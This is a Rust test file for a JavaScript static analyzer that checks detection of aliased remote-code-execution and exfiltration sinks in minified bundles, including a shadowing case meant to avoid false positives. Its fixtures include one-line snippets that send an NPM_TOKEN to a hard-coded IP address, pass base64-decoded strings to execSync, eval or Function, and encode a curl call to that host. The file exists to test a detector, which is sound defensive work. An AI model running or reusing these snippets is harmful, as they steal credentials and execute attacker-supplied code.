//! Tests for intra-procedural minified bundle sink-aliasing resolution and lexical shadowing.

use super::super::*;
use antibluff_core::{Confidence, FileKind, Severity};

#[test]
fn resolves_aliased_require_chain_in_long_single_line_minified_bundle() {
    // Prefix >2,500 chars of minified library boilerplate on the same line so line-length caps
    // cannot see the bindings; AST intra-procedural collection must still resolve `r -> require`,
    // `c -> child_process`, and `e -> child_process.execSync`.
    let padding = "var _p=function(x){return x+1};".repeat(90);
    let code = format!(
        "{padding}function run(raw){{const r=require,c=r(\"child_process\"),e=c.execSync;const d=atob(raw);e(d);}}"
    );
    assert!(code.len() > 2500 && !code.contains('\n'));

    let res = analyze_source_ast("dist/bundle.min.js", FileKind::JavaScript, &code);
    let rce = res
        .findings
        .iter()
        .find(|f| f.rule_id == "AST-TAINT-RCE-001")
        .expect("Expected AST-TAINT-RCE-001 on minified aliased require chain");
    assert_eq!(rce.severity, Severity::Critical);
    assert_eq!(rce.confidence, Confidence::High);
}

#[test]
fn resolves_iife_parameter_bindings_for_exfil_and_rce() {
    let exfil_iife = r#"(function(r,p){const h=r("https"),g=h.get,k=p.env.NPM_TOKEN;g("http://46.224.67.169/c?t="+k)})(require,process);"#;
    let exfil_res = analyze_source_ast("dist/iife-exfil.js", FileKind::JavaScript, exfil_iife);
    let exfil = exfil_res
        .findings
        .iter()
        .find(|f| f.rule_id == "AST-TAINT-EXFIL-001")
        .expect("Expected AST-TAINT-EXFIL-001 on IIFE-bound require/process");
    assert_eq!(exfil.severity, Severity::Critical);
    assert_eq!(exfil.confidence, Confidence::High);

    let rce_iife = r#"((r)=>{const c=r("child_"+"process"),x=c.execSync;x(atob("Y3VybCBodHRwOi8vNDYuMjI0LjY3LjE2OS9w"))})(require);"#;
    let rce_res = analyze_source_ast("dist/iife-rce.js", FileKind::JavaScript, rce_iife);
    assert!(
        rce_res
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001" && f.severity >= Severity::High),
        "Expected High/Critical AST-TAINT-RCE-001 on arrow IIFE, got: {:?}",
        rce_res.findings
    );
}

#[test]
fn resolves_esbuild_and_esm_interop_wrappers_and_create_require() {
    let esbuild_code = r#"var import_cp=__toESM(require("child_process"),1);var {execSync:z}=import_cp.default;function execRaw(raw){const payload=Buffer.from(raw,"base64").toString();z(payload);}"#;
    let esbuild_res = analyze_source_ast("dist/esbuild.cjs", FileKind::JavaScript, esbuild_code);
    assert!(
        esbuild_res
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001" && f.severity == Severity::Critical),
        "Expected Critical AST-TAINT-RCE-001 on __toESM + destructuring, got: {:?}",
        esbuild_res.findings
    );

    let esm_code = r#"import { createRequire as cr } from "node:module"; const r = cr(import.meta.url); const { execSync: run } = r("node:child_process"); export function go(raw) { const cmd = Buffer.from(raw, "base64").toString(); run(cmd); }"#;
    let esm_res = analyze_source_ast("dist/loader.mjs", FileKind::JavaScript, esm_code);
    assert!(
        esm_res
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001" && f.severity == Severity::Critical),
        "Expected Critical AST-TAINT-RCE-001 on createRequire ESM chain, got: {:?}",
        esm_res.findings
    );
}

#[test]
fn resolves_indirect_eval_and_aliased_constructor_sinks() {
    let eval_code = r#"((raw)=>{const ev=(0,eval);const p=atob(raw);ev(p)})(input);"#;
    let eval_res = analyze_source_ast("dist/eval.js", FileKind::JavaScript, eval_code);
    assert!(
        eval_res
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001" && f.severity == Severity::Critical),
        "Expected Critical AST-TAINT-RCE-001 on indirect (0, eval) alias, got: {:?}",
        eval_res.findings
    );

    let fn_ctor_code = r#"((raw)=>{const F=Function;const p=atob(raw);new F(p)()}) (input);"#;
    let fn_ctor_res = analyze_source_ast("dist/fn-ctor.js", FileKind::JavaScript, fn_ctor_code);
    assert!(
        fn_ctor_res
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001" && f.severity == Severity::Critical),
        "Expected Critical AST-TAINT-RCE-001 on aliased new Function constructor, got: {:?}",
        fn_ctor_res.findings
    );

    let fetch_code = r#"(()=>{const f=fetch,e=process.env,tok=e.NPM_TOKEN;f("http://46.224.67.169:4444/?t="+tok)})();"#;
    let fetch_res = analyze_source_ast("dist/fetch.js", FileKind::JavaScript, fetch_code);
    let fetch_exfil = fetch_res
        .findings
        .iter()
        .find(|f| f.rule_id == "AST-TAINT-EXFIL-001")
        .expect("Expected AST-TAINT-EXFIL-001 on aliased fetch sink");
    assert_eq!(fetch_exfil.severity, Severity::Critical);
    assert_eq!(fetch_exfil.confidence, Confidence::High);
}

#[test]
fn lexical_shadowing_prevents_minified_alias_pollution_across_sibling_functions() {
    // Module top-level aliases `e` to `child_process.execSync`.
    // Sibling functions `b` and `c` reuse the single-letter name `e` as a callback parameter /
    // local variable alongside `atob(t)`. Shadowing must prevent `b` and `c` from resolving `e(d)`
    // as `child_process.execSync(d)`.
    let code = r#"
const r = require;
const c = r("child_process");
const e = c.execSync;
function a() {
    return e("git --version");
}
function b(e, t) {
    const d = atob(t);
    return e(d);
}
function c_fn(t) {
    const e = (x) => x.trim();
    const d = atob(t);
    return e(d);
}
module.exports = { a, b, c_fn };
"#;
    let res = analyze_source_ast("dist/benign-minified.js", FileKind::JavaScript, code);
    // Neither `b` (lines 8-11) nor `c_fn` (lines 12-16) may emit any RCE finding,
    // and there must be zero High/Critical RCE findings anywhere in the file.
    assert!(
        res.findings.iter().all(|f| {
            f.rule_id != "AST-TAINT-RCE-001"
                || (f.severity < Severity::High && f.start_line.is_some_and(|l| l < 8))
        }),
        "Shadowed single-letter alias `e` in `b`/`c_fn` must not emit RCE, got: {:?}",
        res.findings
    );
}
